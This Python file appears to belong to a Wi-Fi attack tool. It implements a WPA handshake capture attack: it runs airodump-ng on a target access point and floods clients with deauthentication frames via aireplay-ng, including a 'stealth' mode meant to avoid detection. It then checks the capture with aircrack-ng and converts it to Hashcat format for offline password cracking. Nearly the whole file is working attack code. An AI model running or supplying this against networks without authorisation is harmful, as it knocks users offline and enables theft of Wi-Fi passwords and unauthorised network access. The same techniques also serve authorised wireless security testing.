"""Handshake capture attack implementation."""

import subprocess
import os
import time
import re
from rich.console import Console

console = Console()

class HandshakeAttack:
    def __init__(self, interface):
        self.interface = interface
        self.capture_prefix = "handshake"
        self.hash_file = "handshake.22000"
        self.stealth_mode = False
        self.aggressive_mode = False
    
    def execute(self, target):
        """Execute handshake capture attack."""
        console.print("[bold cyan]Executing Handshake Capture Attack...[/bold cyan]")
        
        bssid = target['bssid']
        channel = target['channel']
        
        # Step 1: Start capturing
        console.print(f"[yellow]Starting capture on channel {channel}...[/yellow]")
        capture_process = self._start_capture(bssid, channel)
        
        if not capture_process:
            console.print("[red]Failed to start capture[/red]")
            return None
        
        # Step 2: Deauthenticate clients
        time.sleep(2)  # Let capture start
        console.print("[yellow]Deauthenticating clients...[/yellow]")
        self._deauth_clients(bssid, aggressive=self.aggressive_mode, stealth=self.stealth_mode)
        
        # Step 3: Wait for handshake
        console.print("[yellow]Waiting for handshake capture (30 seconds)...[/yellow]")
        time.sleep(30)
        
        # Step 4: Stop capture
        capture_process.terminate()
        capture_process.wait()
        
        # Step 5: Check for handshake
        console.print("[yellow]Checking for captured handshake...[/yellow]")
        cap_file = f"{self.capture_prefix}-01.cap"
        
        if not os.path.exists(cap_file):
            console.print("[red]Capture file not found[/red]")
            return None
        
        if not self._verify_handshake(cap_file, bssid):
            console.print("[red]No handshake captured. Try again or use different attack.[/red]")
            return None
        
        console.print("[green]✓ Handshake captured successfully[/green]")
        
        # Step 6: Convert to Hashcat format
        console.print("[yellow]Converting to Hashcat format...[/yellow]")
        if not self._convert_to_hashcat(cap_file):
            console.print("[red]Failed to convert capture file[/red]")
            return None
        
        console.print("[green]✓ Converted to Hashcat format[/green]")
        
        return self.hash_file
    
    def _start_capture(self, bssid, channel):
        """Start airodump-ng capture."""
        try:
            cmd = [
                'airodump-ng',
                '-c', str(channel),
                '--bssid', bssid,
                '-w', self.capture_prefix,
                self.interface
            ]
            
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            
            return process
            
        except Exception as e:
            console.print(f"[red]Error starting capture: {e}[/red]")
            return None
    
    def _deauth_clients(self, bssid, count=10, aggressive=False, stealth=False):
        """Send deauthentication packets."""
        try:
            if aggressive:
                # Aggressive mode: More packets, faster
                count = 50
                console.print("[yellow]⚡ Aggressive deauth mode enabled[/yellow]")
            elif stealth:
                # Stealth mode: Slower, less suspicious
                count = 5
                import time
                console.print("[dim]🥷 Stealth mode: Slow deauth to avoid detection[/dim]")
            
            cmd = [
                'aireplay-ng',
                '--deauth', str(count),
                '-a', bssid,
                self.interface
            ]
            
            if stealth:
                # Send deauth packets slowly
                for i in range(count):
                    subprocess.run(cmd[:3] + ['1'] + cmd[4:], 
                                 stdout=subprocess.DEVNULL, 
                                 stderr=subprocess.DEVNULL, 
                                 timeout=5)
                    time.sleep(2)  # Wait between packets
            else:
                subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15)
            
        except Exception as e:
            console.print(f"[red]Error during deauth: {e}[/red]")
    
    def _verify_handshake(self, cap_file, bssid):
        """Verify if handshake was captured."""
        try:
            cmd = ['aircrack-ng', cap_file]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Check if output contains handshake indication
            if 'handshake' in result.stdout.lower() or '1 handshake' in result.stdout:
                return True
            
            return False
            
        except Exception as e:
            console.print(f"[red]Error verifying handshake: {e}[/red]")
            return False
    
    def _convert_to_hashcat(self, cap_file):
        """Convert capture file to Hashcat format."""
        try:
            cmd = [
                'hcxpcapngtool',
                '-o', self.hash_file,
                cap_file
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            if os.path.exists(self.hash_file) and os.path.getsize(self.hash_file) > 0:
                return True
            
            return False
            
        except Exception as e:
            console.print(f"[red]Error converting to Hashcat format: {e}[/red]")
            return False
    
    def cleanup(self):
        """Clean up temporary files."""
        import glob
        for file in glob.glob(f"{self.capture_prefix}*"):
            try:
                os.remove(file)
            except:
                pass
        
        if os.path.exists(self.hash_file):
            try:
                os.remove(self.hash_file)
            except:
                pass
